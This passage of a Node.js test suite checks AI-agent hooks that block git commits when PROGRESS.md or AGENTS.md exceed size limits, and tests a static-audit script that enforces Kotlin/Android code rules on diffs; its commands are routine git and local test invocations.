import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, before, describe, test } from "node:test";
import { fileURLToPath } from "node:url";

import {
  auditDiff,
  detectTriggeredSkillsFromDiff,
  extractTopLevelKotlinTypes,
  findRoomMigrationRanges,
  hasNonNullableReferenceField,
  parseLintXml,
  parseRequiredSkillsFromSpec,
  parseUnifiedDiff
} from "../.agents/skills/workflow-validator/scripts/static-audit.mjs";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const REPO_ROOT = path.resolve(__dirname, "..");

const CHECK_AGENTS_JS = path.join(
  REPO_ROOT,
  ".agents/skills/agent-safety-hooks/references/check-agents-size.template.js"
);
const CHECK_AGENTS_PS1 = path.join(
  REPO_ROOT,
  ".agents/skills/agent-safety-hooks/references/check-agents-size.template.ps1"
);
const CHECK_PROGRESS_JS = path.join(
  REPO_ROOT,
  ".agents/skills/agent-safety-hooks/references/check-progress-size.template.js"
);
const CHECK_PROGRESS_PS1 = path.join(
  REPO_ROOT,
  ".agents/skills/agent-safety-hooks/references/check-progress-size.template.ps1"
);
const STATIC_AUDIT_SCRIPT = path.join(
  REPO_ROOT,
  ".agents/skills/workflow-validator/scripts/static-audit.mjs"
);

const PROVIDERS = [
  { name: "claude", dir: ".claude/hooks" },
  { name: "cursor", dir: ".cursor/hooks" },
  { name: "antigravity", dir: ".agents/hooks" }
];

function makeShellPayload(provider, command, cwd = "") {
  if (provider === "claude") {
    return JSON.stringify({
      hook_event_name: "PreToolUse",
      tool_name: "Bash",
      cwd,
      tool_input: { command }
    });
  }
  if (provider === "cursor") {
    return JSON.stringify({
      hook_event_name: "beforeShellExecution",
      workspace_root: cwd,
      command
    });
  }
  return JSON.stringify({
    cwd,
    toolCall: {
      name: "run_command",
      args: { CommandLine: command }
    }
  });
}

function runHook(scriptPath, stdinText, cwd) {
  return spawnSync(process.execPath, [scriptPath], {
    input: stdinText,
    encoding: "utf8",
    cwd
  });
}

function assertAllowed(provider, result, ctx) {
  assert.equal(result.status, 0, `${provider} allow exit (${ctx}): stderr=${result.stderr}`);
  const out = result.stdout.trim();
  if (provider === "claude") {
    assert.equal(out, "", `${provider} allow stdout (${ctx}): ${out}`);
  } else if (provider === "cursor") {
    assert.equal(JSON.parse(out).permission, "allow", `${provider} allow (${ctx}): ${out}`);
  } else {
    assert.equal(JSON.parse(out).decision, "allow", `${provider} allow (${ctx}): ${out}`);
  }
}

function assertDenied(provider, result, ctx, expectedExitCode = 0) {
  assert.equal(result.status, expectedExitCode, `${provider} deny exit (${ctx}): stderr=${result.stderr}`);
  const parsed = JSON.parse(result.stdout.trim());
  if (provider === "claude") {
    assert.equal(parsed?.hookSpecificOutput?.permissionDecision, "deny", `${provider} deny (${ctx})`);
  } else if (provider === "cursor") {
    assert.equal(parsed.permission, "deny", `${provider} deny (${ctx})`);
  } else {
    assert.equal(parsed.decision, "deny", `${provider} deny (${ctx})`);
  }
}

describe("v3.0 Size Guard Hooks (check-progress-size & check-agents-size)", () => {
  let tmpRoot;
  let otherDir;
  let agentsCwd;
  const hooks = {};

  before(() => {
    tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "aaf-size-hooks-test-"));
    otherDir = path.join(tmpRoot, "git-c-target");
    agentsCwd = path.join(tmpRoot, ".agents");
    fs.mkdirSync(otherDir, { recursive: true });
    fs.mkdirSync(agentsCwd, { recursive: true });

    for (const provider of PROVIDERS) {
      const dir = path.join(tmpRoot, provider.dir);
      fs.mkdirSync(dir, { recursive: true });
      const progressHook = path.join(dir, "check-progress-size.js");
      const agentsHook = path.join(dir, "check-agents-size.js");
      fs.copyFileSync(CHECK_PROGRESS_JS, progressHook);
      fs.copyFileSync(CHECK_AGENTS_JS, agentsHook);
      hooks[provider.name] = { progressHook, agentsHook };
    }
  });

  after(() => {
    if (tmpRoot && fs.existsSync(tmpRoot)) {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  });

  test("check-progress-size.js allows compact PROGRESS.md (<= 80 lines / 4 KB) and denies > 80 lines or > 4 KB across all 3 providers", () => {
    const okProgress = Array.from({ length: 40 }, (_, i) => `- item ${i + 1}`).join("\n") + "\n";
    fs.writeFileSync(path.join(tmpRoot, "PROGRESS.md"), okProgress, "utf8");

    for (const provider of PROVIDERS) {
      const res = runHook(
        hooks[provider.name].progressHook,
        makeShellPayload(provider.name, 'git commit -m "chore: compact"', tmpRoot),
        agentsCwd
      );
      assertAllowed(provider.name, res, "compact PROGRESS.md");
    }

    // Exceed line cap (85 lines)
    const tooManyLines = Array.from({ length: 85 }, (_, i) => `- line ${i + 1}`).join("\n") + "\n";
    fs.writeFileSync(path.join(tmpRoot, "PROGRESS.md"), tooManyLines, "utf8");

    for (const provider of PROVIDERS) {
      const res = runHook(
        hooks[provider.name].progressHook,
        makeShellPayload(provider.name, 'git commit -m "chore: bloated"', tmpRoot),
        agentsCwd
      );
      assertDenied(provider.name, res, "85-line PROGRESS.md");
    }

    // Exceed byte cap (4.5 KB in 10 lines)
    const tooManyBytes = Array.from({ length: 10 }, () => "x".repeat(460)).join("\n") + "\n";
    fs.writeFileSync(path.join(tmpRoot, "PROGRESS.md"), tooManyBytes, "utf8");

    for (const provider of PROVIDERS) {
      const res = runHook(
        hooks[provider.name].progressHook,
        makeShellPayload(provider.name, 'git commit -m "chore: wide"', tmpRoot),
        agentsCwd
      );
      assertDenied(provider.name, res, "4.5KB PROGRESS.md");
    }

    // git -C <dir> resolves target repo directory cleanly
    fs.writeFileSync(path.join(otherDir, "PROGRESS.md"), tooManyLines, "utf8");
    fs.writeFileSync(path.join(tmpRoot, "PROGRESS.md"), okProgress, "utf8");
    for (const provider of PROVIDERS) {
      const res = runHook(
        hooks[provider.name].progressHook,
        makeShellPayload(provider.name, `git -C "${otherDir}" commit -m "chore: other"`, tmpRoot),
        agentsCwd
      );
      assertDenied(provider.name, res, "git -C bloated PROGRESS.md");
    }
  });

  test("check-agents-size.js resolves payload.cwd, git -C, and fails closed on malformed JSON", () => {
    const bloatedAgents = Array.from({ length: 125 }, (_, i) => `- rule ${i + 1}`).join("\n") + "\n";
    fs.writeFileSync(path.join(otherDir, "AGENTS.md"), bloatedAgents, "utf8");

    for (const provider of PROVIDERS) {
      const resC = runHook(
        hooks[provider.name].agentsHook,
        makeShellPayload(provider.name, `git -C "${otherDir}" commit -m "docs: update"`, tmpRoot),
        agentsCwd
      );
      assertDenied(provider.name, resC, "git -C bloated AGENTS.md");

      const badProgress = runHook(hooks[provider.name].progressHook, "{broken", agentsCwd);
      assert.ok(badProgress.stderr.trim().length > 0);
      assertDenied(provider.name, badProgress, "malformed progress hook", provider.name === "antigravity" ? 0 : 2);

      const badAgents = runHook(hooks[provider.name].agentsHook, "{broken", agentsCwd);
      assert.ok(badAgents.stderr.trim().length > 0);
      assertDenied(provider.name, badAgents, "malformed agents hook", provider.name === "antigravity" ? 0 : 2);
    }
  });

  test("PowerShell size guard templates pass AST syntax validation and runtime checks when PowerShell is available", () => {
    const psBin = process.platform === "win32" ? "powershell.exe" : "pwsh";
    const probe = spawnSync(psBin, ["-NoProfile", "-Command", "$PSVersionTable.PSVersion.ToString()"], {
      encoding: "utf8"
    });
    if (probe.error || probe.status !== 0) return;

    for (const psFile of [CHECK_AGENTS_PS1, CHECK_PROGRESS_PS1]) {
      const checkCmd = [
        "$tokens = $null; $errors = $null;",
        `[void][System.Management.Automation.Language.Parser]::ParseFile('${psFile.replace(/'/g, "''")}', [ref]$tokens, [ref]$errors);`,
        "if ($errors.Count -gt 0) { $errors | ForEach-Object { [Console]::Error.WriteLine($_.Message) }; exit 1 }"
      ].join(" ");
      const res = spawnSync(psBin, ["-NoProfile", "-Command", checkCmd], { encoding: "utf8" });
      assert.equal(res.status, 0, `PS1 syntax error in ${path.basename(psFile)}: ${res.stderr}`);
    }

    const claudeDir = path.join(tmpRoot, ".claude/hooks");
    const psProgress = path.join(claudeDir, "check-progress-size.ps1");
    fs.copyFileSync(CHECK_PROGRESS_PS1, psProgress);

    const tooManyLines = Array.from({ length: 85 }, (_, i) => `- line ${i + 1}`).join("\n") + "\n";
    fs.writeFileSync(path.join(otherDir, "PROGRESS.md"), tooManyLines, "utf8");

    const denyRes = spawnSync(
      psBin,
      ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", psProgress],
      {
        input: makeShellPayload("claude", `git -C "${otherDir}" commit -m "chore: test"`, tmpRoot),
        encoding: "utf8",
        cwd: agentsCwd
      }
    );
    assertDenied("claude", denyRes, "ps1 check-progress-size deny");

    const arrayRes = spawnSync(
      psBin,
      ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", psProgress],
      {
        input: "[{}]",
        encoding: "utf8",
        cwd: agentsCwd
      }
    );
    assertDenied("claude", arrayRes, "ps1 check-progress-size denies single-element JSON array", 2);
  });

  test("size guard hooks resist ReDoS backtracking, ignore post-commit -C, and inspect staged git index blobs", () => {
    const manyFlagsCmd = `git ${Array.from({ length: 45 }, () => "-p").join(" ")} status`;

    for (const hookPath of [hooks.antigravity.agentsHook, hooks.antigravity.progressHook]) {
      const startMs = Date.now();
      const res = runHook(hookPath, makeShellPayload("antigravity", manyFlagsCmd, tmpRoot), agentsCwd);
      const elapsedMs = Date.now() - startMs;
      assertAllowed("antigravity", res, `45 short flags non-commit (${path.basename(hookPath)})`);
      assert.ok(elapsedMs < 2000, `Expected linear runtime < 2000ms, got ${elapsedMs}ms`);

      // JSON arrays must fail closed as non-object payloads
      assertDenied("antigravity", runHook(hookPath, "[]", agentsCwd), `empty JSON array (${path.basename(hookPath)})`);
      assertDenied("antigravity", runHook(hookPath, "[{}]", agentsCwd), `single-object JSON array (${path.basename(hookPath)})`);
    }

    // Real git repo: staged index vs working tree divergence + git commit -C HEAD
    const gitRepo = fs.mkdtempSync(path.join(os.tmpdir(), "aaf-staged-hook-"));
    const git = (args) =>
      execFileSync("git", args, {
        cwd: gitRepo,
        encoding: "utf8",
        stdio: ["ignore", "pipe", "pipe"]
      }).trim();

    try {
      git(["init", "-b", "main"]);
      git(["config", "user.email", "test@foundation.local"]);
      git(["config", "user.name", "Foundation Test"]);

      const okProgress = Array.from({ length: 20 }, (_, i) => `- item ${i + 1}`).join("\n") + "\n";
      const bloatedProgress = Array.from({ length: 90 }, (_, i) => `- line ${i + 1}`).join("\n") + "\n";

      // Stage bloated PROGRESS.md, then shrink working tree without re-staging -> must DENY `git commit`
      fs.writeFileSync(path.join(gitRepo, "PROGRESS.md"), bloatedProgress, "utf8");
      git(["add", "PROGRESS.md"]);
      fs.writeFileSync(path.join(gitRepo, "PROGRESS.md"), okProgress, "utf8");

      const denyStaged = runHook(
        hooks.antigravity.progressHook,
        makeShellPayload("antigravity", 'git commit -m "chore: staged bloated"', gitRepo),
        agentsCwd
      );
      assertDenied("antigravity", denyStaged, "staged bloated PROGRESS.md despite compact working tree");

      // Stage compact PROGRESS.md, then bloat working tree without staging -> ALLOW `git commit`, DENY `git commit -am`
      fs.writeFileSync(path.join(gitRepo, "PROGRESS.md"), okProgress, "utf8");
      git(["add", "PROGRESS.md"]);
      fs.writeFileSync(path.join(gitRepo, "PROGRESS.md"), bloatedProgress, "utf8");

      const allowCompactStaged = runHook(
        hooks.antigravity.progressHook,
        makeShellPayload("antigravity", 'git commit -m "chore: staged ok"', gitRepo),
        agentsCwd
      );
      assertAllowed("antigravity", allowCompactStaged, "staged compact PROGRESS.md despite bloated unstaged working tree");

      const denyCommitAll = runHook(
        hooks.antigravity.progressHook,
        makeShellPayload("antigravity", 'git commit -am "chore: commit all"', gitRepo),
        agentsCwd
      );
      assertDenied("antigravity", denyCommitAll, "git commit -am reads bloated working tree PROGRESS.md");

      // Post-commit `-C HEAD` must NOT be misread as repo directory `-C <dir>`
      const allowReuseMsg = runHook(
        hooks.antigravity.progressHook,
        makeShellPayload("antigravity", "git commit -C HEAD --no-edit", gitRepo),
        agentsCwd
      );
      assertAllowed("antigravity", allowReuseMsg, "git commit -C HEAD resolves repo cwd, not literal HEAD dir");
    } finally {
      fs.rmSync(gitRepo, { recursive: true, force: true });
    }
  });
});

describe("v3.0 Deterministic static-audit.mjs Matrix", () => {
  test("catches diff-scoped blockers while keeping pre-existing legacy debt non-blocking", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "aaf-static-audit-"));
    const git = (args) =>
      execFileSync("git", args, {
        cwd: tmpRepo,
        encoding: "utf8",
        stdio: ["ignore", "pipe", "pipe"]
      }).trim();

    try {
      git(["init", "-b", "feature/demo"]);
      git(["config", "user.email", "test@foundation.local"]);
      git(["config", "user.name", "Foundation Test"]);

      // Baseline with pre-existing legacy ViewModel and 3-test class
      fs.mkdirSync(path.join(tmpRepo, "app/src/main/java/com/demo"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "app/src/test/java/com/demo"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "domain/src/main/java/com/demo"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "app/build/reports"), { recursive: true });

      const legacyVm = [
        "package com.demo",
        "class LegacyViewModel {",
        "    fun oldMethod() {",
        "        _state.value = _state.value.copy(loading = true)",
        "    }",
        "    fun safeMethod() {",
        "        val x = 1",
        "    }",
        "}"
      ].join("\n") + "\n";
      fs.writeFileSync(path.join(tmpRepo, "app/src/main/java/com/demo/LegacyViewModel.kt"), legacyVm);

      const existingTest = [
        "package com.demo",
        "class ExistingTest {",
        "    @Test fun t1() {}",
        "    @Test fun t2() {}",
        "    @Test fun t3() {}",
        "}"
      ].join("\n") + "\n";
      fs.writeFileSync(path.join(tmpRepo, "app/src/test/java/com/demo/ExistingTest.kt"), existingTest);

      git(["add", "."]);
      git(["commit", "-m", "chore: baseline"]);
      git(["checkout", "-b", "wt/impl-demo"]);

      // Case 1: Clean localized edit to LegacyViewModel (line 7) + Lint warning ONLY on untouched legacy line 4
      const updatedLegacyVm = legacyVm.replace("val x = 1", "val x = 2");
      fs.writeFileSync(path.join(tmpRepo, "app/src/main/java/com/demo/LegacyViewModel.kt"), updatedLegacyVm);

      const lintXmlLegacyOnly = [
        '<?xml version="1.0" encoding="UTF-8"?>',
        "<issues>",
        '  <issue id="OldWarn" severity="Warning" message="Old warning on line 4">',
        `    <location file="${path.join(tmpRepo, "app/src/main/java/com/demo/LegacyViewModel.kt")}" line="4" column="5"/>`,
        "  </issue>",
        "</issues>"
      ].join("\n");
      fs.writeFileSync(path.join(tmpRepo, "app/build/reports/lint-results-debug.xml"), lintXmlLegacyOnly);

      const passRun = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/demo", "--cwd", tmpRepo, "--json"],
        { encoding: "utf8" }
      );
      assert.equal(passRun.status, 0, `Legacy untouched debt must NOT block: ${passRun.stdout} ${passRun.stderr}`);
      const passJson = JSON.parse(passRun.stdout);
      assert.equal(passJson.blockers.length, 0);
      assert.ok(passJson.preExistingInfo.some((i) => i.rule === "PRE_EXISTING_VM_STATE_VALUE"));
      assert.ok(passJson.preExistingInfo.some((i) => i.rule === "PRE_EXISTING_LINT_OldWarn"));

      // Case 2: Introduce real blockers:
      // - Android import in :domain
      // - 4th @Test added to ExistingTest (3 pre-existing + 1 added = 4 > 3)
      // - KDoc on @Preview
      // - Lint warning on modified hunk line 7 of LegacyViewModel
      fs.writeFileSync(
        path.join(tmpRepo, "domain/src/main/java/com/demo/BadModel.kt"),
        "package com.demo\nimport android.util.Log\nclass BadModel\n"
      );
      const lastBrace = existingTest.lastIndexOf("}");
      fs.writeFileSync(
        path.join(tmpRepo, "app/src/test/java/com/demo/ExistingTest.kt"),
        existingTest.slice(0, lastBrace) + "    @Test fun t4() {}\n}\n"
      );
      fs.writeFileSync(
        path.join(tmpRepo, "app/src/main/java/com/demo/MyScreen.kt"),
        [
          "package com.demo",
          "/** Bad KDoc on Preview. */",
          "@Preview",
          "fun MyScreenPreview() {",
          "    val s = remember { mutableStateOf(0) }",
          "}"
        ].join("\n") + "\n"
      );
      const lintXmlModifiedHunk = [
        '<?xml version="1.0" encoding="UTF-8"?>',
        "<issues>",
        '  <issue id="NewWarn" severity="Warning" message="New warning on modified line 7">',
        `    <location file="${path.join(tmpRepo, "app/src/main/java/com/demo/LegacyViewModel.kt")}" line="7" column="5"/>`,
        "  </issue>",
        "</issues>"
      ].join("\n");
      fs.writeFileSync(path.join(tmpRepo, "app/build/reports/lint-results-debug.xml"), lintXmlModifiedHunk);

      git(["add", "domain/src/main/java/com/demo/BadModel.kt", "app/src/main/java/com/demo/MyScreen.kt"]);

      const failRun = spawnSync(
        process.execPath,
        [STATIC_AUDIT_SCRIPT, "--base", "feature/demo", "--cwd", tmpRepo, "--json"],
        { encoding: "utf8" }
      );
      assert.equal(failRun.status, 1, `Expected exit 1 on blockers: ${failRun.stdout}`);
      const failJson = JSON.parse(failRun.stdout);
      const blockerRules = failJson.blockers.map((b) => b.rule);
      assert.ok(blockerRules.includes("DOMAIN_PURITY"), `Missing DOMAIN_PURITY: ${blockerRules}`);
      assert.ok(blockerRules.includes("TEST_BUDGET_CLASS"), `Missing TEST_BUDGET_CLASS: ${blockerRules}`);
      assert.ok(blockerRules.includes("FORBIDDEN_KDOC_PREVIEW"), `Missing FORBIDDEN_KDOC_PREVIEW: ${blockerRules}`);
      assert.ok(blockerRules.includes("LINT_NewWarn"), `Missing LINT_NewWarn: ${blockerRules}`);
      assert.ok(
        failJson.warnings.some((w) => w.rule === "SCREEN_PLAIN_REMEMBER"),
        "Expected SCREEN_PLAIN_REMEMBER warning"
      );
    } finally {
      if (fs.existsSync(tmpRepo)) {
        fs.rmSync(tmpRepo, { recursive: true, force: true });
      }
    }
  });

  test("parseUnifiedDiff, parseLintXml, and auditDiff enforce remaining unit-level rules (MockK, KDoc in Test, Dispatchers.IO, Memory Leak cue)", () => {
    const diff = [
      "diff --git a/data/src/main/java/RepoRoomDataSource.kt b/data/src/main/java/RepoRoomDataSource.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/data/src/main/java/RepoRoomDataSource.kt",
      "@@ -0,0 +1,4 @@",
      "+class RepoRoomDataSourceImpl {",
      "+    suspend fun fetch() = withContext(Dispatchers.IO) {}",
      "+    @SuppressLint(\"Hardcoded\") fun bad() {}",
      "+}",
      "diff --git a/app/src/test/java/FooTest.kt b/app/src/test/java/FooTest.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/test/java/FooTest.kt",
      "@@ -0,0 +1,4 @@",
      "+import io.mockk.mockk",
      "+/** Forbidden test KDoc */",
      "+class FooTest {",
      "+    @Test fun one() {}",
      "+}",
      "diff --git a/app/src/main/java/MainViewModel.kt b/app/src/main/java/MainViewModel.kt",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/app/src/main/java/MainViewModel.kt",
      "@@ -0,0 +1,3 @@",
      "+class MainViewModel(private val activity: Activity) {",
      "+    init { launch {} }",
      "+}"
    ].join("\n");

    const entries = parseUnifiedDiff(diff);
    const result = auditDiff({ entries, readFile: () => "" });
    const blockerRules = result.blockers.map((b) => b.rule);
    const warningRules = result.warnings.map((w) => w.rule);

    assert.ok(blockerRules.includes("REDUNDANT_IO_DISPATCHER"));
    assert.ok(blockerRules.includes("NEW_SUPPRESSION"));
    assert.ok(blockerRules.includes("FORBIDDEN_MOCKK"));
    assert.ok(blockerRules.includes("FORBIDDEN_KDOC_TEST"));
    assert.ok(blockerRules.includes("VM_INIT_BLOCK"));
    assert.ok(warningRules.includes("PUBLIC_IMPL_IN_DATA"));
    assert.ok(warningRules.includes("MEMORY_LEAK_CONTEXT_CUE"));

    const parsedLint = parseLintXml(
      '<issues><issue id="MissingPermission" severity="Error" message="Check perms"><location file="app/Main.kt" line="12"/></issue></issues>'
    );
    assert.equal(parsedLint.length, 1);
    assert.equal(parsedLint[0].id, "MissingPermission");
    assert.equal(parsedLint[0].line, 12);
  });

  test("v3.3 Enforcement Manifest emits PITEST_REQUIRED, SNAPSHOT_VISUAL_AUDIT_REQUIRED, ROOM_MIGRATION_CHANGED, and PR-leak warnings", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "aaf-v33-manifest-"));
    try {
      fs.writeFileSync(path.join(tmpRepo, "gradle.properties"), "pitest.enabled=true\n", "utf8");
      fs.mkdirSync(path.join(tmpRepo, "domain/src/main/java/com/demo"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "data/src/main/java/com/demo/response"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "app/src/main/java/com/demo/db"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, "domain/build.gradle.kts"),
        'plugins { id("org.jetbrains.kotlin.jvm"); alias(libs.plugins.demo.jvm.pitest) }\n',
        "utf8"
      );
      fs.writeFileSync(
        path.join(tmpRepo, "data/build.gradle.kts"),
        'plugins { id("org.jetbrains.kotlin.jvm"); alias(libs.plugins.demo.jvm.pitest) }\n',
        "utf8"
      );
      fs.writeFileSync(
        path.join(tmpRepo, "app/build.gradle.kts"),
        'plugins { id("com.android.application") }\n',
        "utf8"
      );

      const rainWindowSrc = "package com.demo\nenum class RainWindow(val hours: Int) { LAST_HOUR(1) }\n";
      const dtoSrc = [
        "package com.demo.response",
        "import com.google.gson.annotations.SerializedName",
        "data class WeatherDto(@SerializedName(\"name\") val cityName: String)"
      ].join("\n") + "\n";
      const dbSrc = [
        "package com.demo.db",
        "private const val FETCH_TIMEOUT_MS = 10_000L",
        "internal interface FetchCallbacks",
        "val MIGRATION_3_4 = object : Migration(3, 4) {}"
      ].join("\n") + "\n";

      fs.writeFileSync(path.join(tmpRepo, "domain/src/main/java/com/demo/RainWindow.kt"), rainWindowSrc);
      fs.writeFileSync(path.join(tmpRepo, "data/src/main/java/com/demo/response/WeatherDto.kt"), dtoSrc);
      fs.writeFileSync(path.join(tmpRepo, "app/src/main/java/com/demo/db/Migrations.kt"), dbSrc);

      const diff = [
        "diff --git a/domain/src/main/java/com/demo/RainWindow.kt b/domain/src/main/java/com/demo/RainWindow.kt",
        "new file mode 100644",
        "--- /dev/null",
        "+++ b/domain/src/main/java/com/demo/RainWindow.kt",
        "@@ -0,0 +1,2 @@",
        "+package com.demo",
        "+enum class RainWindow(val hours: Int) { LAST_HOUR(1) }",
        "diff --git a/data/src/main/java/com/demo/response/WeatherDto.kt b/data/src/main/java/com/demo/response/WeatherDto.kt",
        "new file mode 100644",
        "--- /dev/null",
        "+++ b/data/src/main/java/com/demo/response/WeatherDto.kt",
        "@@ -0,0 +1,3 @@",
        "+package com.demo.response",
        "+import com.google.gson.annotations.SerializedName",
        "+data class WeatherDto(@SerializedName(\"name\") val cityName: String)",
        "diff --git a/app/src/main/java/com/demo/db/Migrations.kt b/app/src/main/java/com/demo/db/Migrations.kt",
        "new file mode 100644",
        "--- /dev/null",
        "+++ b/app/src/main/java/com/demo/db/Migrations.kt",
        "@@ -0,0 +1,4 @@",
        "+package com.demo.db",
        "+private const val FETCH_TIMEOUT_MS = 10_000L",
        "+internal interface FetchCallbacks",
        "+val MIGRATION_3_4 = object : Migration(3, 4) {}",
        "diff --git a/app/src/test/snapshots/Component.Light.png b/app/src/test/snapshots/Component.Light.png",
        "new file mode 100644",
        "Binary files /dev/null and b/app/src/test/snapshots/Component.Light.png differ"
      ].join("\n");

      const entries = parseUnifiedDiff(diff);
      const result = auditDiff({
        entries,
        repoDir: tmpRepo,
        readFile: (rel) => {
          const full = path.join(tmpRepo, rel);
          return fs.existsSync(full) ? fs.readFileSync(full, "utf8") : null;
        }
      });

      assert.equal(result.blockers.length, 0);
      assert.equal(result.manifest.pitestRequired, true);
      assert.deepEqual(
        result.manifest.pitestTargets.map((t) => `${t.module}::${t.targets.join(",")}`).sort(),
        [":data::com.demo.response.WeatherDto*", ":domain::com.demo.RainWindow*"]
      );
      assert.deepEqual(result.manifest.snapshotVisualAuditRequired, ["app/src/test/snapshots/Component.Light.png"]);
      assert.equal(result.manifest.roomMigrationChanged, true);

      const warningRules = result.warnings.map((w) => w.rule);
      assert.ok(warningRules.includes("DTO_NON_NULL_GSON_RISK"), `Missing DTO_NON_NULL_GSON_RISK: ${warningRules}`);
      assert.ok(warningRules.includes("UNEXPLAINED_TIMING_CONSTANT"), `Missing UNEXPLAINED_TIMING_CONSTANT: ${warningRules}`);
      assert.ok(warningRules.includes("INTERNAL_CONTRACT_KDOC_MISSING"), `Missing INTERNAL_CONTRACT_KDOC_MISSING: ${warningRules}`);
      assert.ok(warningRules.includes("ROOM_MIGRATION_SEMANTIC_CHECK"), `Missing ROOM_MIGRATION_SEMANTIC_CHECK: ${warningRules}`);

      // Regression 1: PITest defaults to enabled when gradle.properties omits pitest.enabled, and disables only on explicit false
      fs.writeFileSync(path.join(tmpRepo, "gradle.properties"), "org.gradle.jvmargs=-Xmx2048m\n", "utf8");
      const defaultEnabled = auditDiff({
        entries,
        repoDir: tmpRepo,
        readFile: (rel) => {
          const full = path.join(tmpRepo, rel);
          return fs.existsSync(full) ? fs.readFileSync(full, "utf8") : null;
        }
      });
      assert.equal(defaultEnabled.manifest.pitestRequired, true, "Omitting pitest.enabled must match Gradle default (enabled)");

      fs.writeFileSync(path.join(tmpRepo, "gradle.properties"), "pitest.enabled=false\n", "utf8");
      const explicitDisabled = auditDiff({
        entries,
        repoDir: tmpRepo,
        readFile: (rel) => {
          const full = path.join(tmpRepo, rel);
          return fs.existsSync(full) ? fs.readFileSync(full, "utf8") : null;
        }
      });
      assert.equal(explicitDisabled.manifest.pitestRequired, false, "Explicit pitest.enabled=false must disable PITEST_REQUIRED");

      // Regression 2: Nullable reference & generic DTO fields must NOT trigger DTO_NON_NULL_GSON_RISK
      assert.equal(hasNonNullableReferenceField("val name: String?"), false);
      assert.equal(hasNonNullableReferenceField("val items: List<String>?"), false);
      assert.equal(hasNonNullableReferenceField("val nested: Map<String, List<Int>>?"), false);
      assert.equal(hasNonNullableReferenceField("val count: Int, val temp: Double"), false);
      assert.equal(hasNonNullableReferenceField("val name: String"), true);
      assert.equal(hasNonNullableReferenceField("val items: List<String>"), true);
      assert.equal(hasNonNullableReferenceField("data class Dto(val ok: String?, val bad: Coordinates)"), true);

      // Regression 3: Editing ONLY the SQL body inside an existing Migration(3, 4) block must still trigger ROOM_MIGRATION_CHANGED
      const migrationFullContent = [
        "package com.demo.db",
        "val MIGRATION_3_4 = object : Migration(3, 4) {",
        "    override fun migrate(db: SupportSQLiteDatabase) {",
        "        db.execSQL(\"ALTER TABLE CityWeather ADD COLUMN rainWindowHours INTEGER DEFAULT NULL\")",
        "        db.execSQL(\"UPDATE CityWeather SET temperature = ROUND((temperature * 10.0) - 273.15, 1)\")",
        "    }",
        "}"
      ].join("\n") + "\n";
      const ranges = findRoomMigrationRanges(migrationFullContent.split("\n"));
      assert.deepEqual(ranges, [{ start: 2, end: 7 }]);

      const bodyOnlyDiff = [
        "diff --git a/app/src/main/java/com/demo/db/Migrations.kt b/app/src/main/java/com/demo/db/Migrations.kt",
        "--- a/app/src/main/java/com/demo/db/Migrations.kt",
        "+++ b/app/src/main/java/com/demo/db/Migrations.kt",
        "@@ -4,0 +5,1 @@",
        "+        db.execSQL(\"UPDATE CityWeather SET temperature = ROUND((temperature * 10.0) - 273.15, 1)\")"
      ].join("\n");
      const bodyOnlyAudit = auditDiff({
        entries: parseUnifiedDiff(bodyOnlyDiff),
        readFile: () => migrationFullContent
      });
      assert.equal(bodyOnlyAudit.manifest.roomMigrationChanged, true, "Body-only migration edit must set ROOM_MIGRATION_CHANGED=true");
      assert.ok(
        bodyOnlyAudit.warnings.some((w) => w.rule === "ROOM_MIGRATION_SEMANTIC_CHECK"),
        "Body-only migration edit must emit ROOM_MIGRATION_SEMANTIC_CHECK"
      );
    } finally {
      fs.rmSync(tmpRepo, { recursive: true, force: true });
    }
  });

  test("v3.3 static-audit hardening covers quoted UTF-8 paths, Groovy/comment Gradle parsing, top-level types, deletion bounds, and mnemonic git prefixes", () => {
    const tmpRepo = fs.mkdtempSync(path.join(os.tmpdir(), "aaf-v33-hardening-"));
    const git = (args) =>
      execFileSync("git", args, {
        cwd: tmpRepo,
        encoding: "utf8",
        stdio: ["ignore", "pipe", "pipe"]
      }).trim();

    try {
      // 1. extractTopLevelKotlinTypes + no-package Kotlin files + commented Android plugins + Groovy applied plugin vs dependency-only gradle/plugins
      assert.deepEqual(
        extractTopLevelKotlinTypes("class Price\nobject CurrencyRegistry {\n  class Nested\n}\ninterface Formatter\n"),
        ["Price", "CurrencyRegistry", "Formatter"]
      );

      fs.mkdirSync(path.join(tmpRepo, "domain/src/main/kotlin"), { recursive: true });
      fs.mkdirSync(path.join(tmpRepo, "gradle/plugins/src/main/kotlin"), { recursive: true });
      fs.writeFileSync(
        path.join(tmpRepo, "domain/build.gradle"),
        '// Do not use com.android.library here\n/* com.android.application */\nplugins {\n  id \'org.jetbrains.kotlin.jvm\'\n  id \'demo.jvm.pitest\'\n}\n',
        "utf8"
      );
      fs.writeFileSync(
        path.join(tmpRepo, "gradle/plugins/build.gradle.kts"),
        "dependencies {\n  implementation(libs.pitest.gradlePlugin)\n}\n",
        "utf8"
      );

      const groovyAndNoPkgDiff = [
        "diff --git a/domain/src/main/kotlin/Money.kt b/domain/src/main/kotlin/Money.kt",
        "--- a/domain/src/main/kotlin/Money.kt",
        "+++ b/domain/src/main/kotlin/Money.kt",
        "@@ -0,0 +1,2 @@",
        "+class Price(val cents: Long)",
        "diff --git a/gradle/plugins/src/main/kotlin/PitestConvention.kt b/gradle/plugins/src/main/kotlin/PitestConvention.kt",
        "--- a/gradle/plugins/src/main/kotlin/PitestConvention.kt",
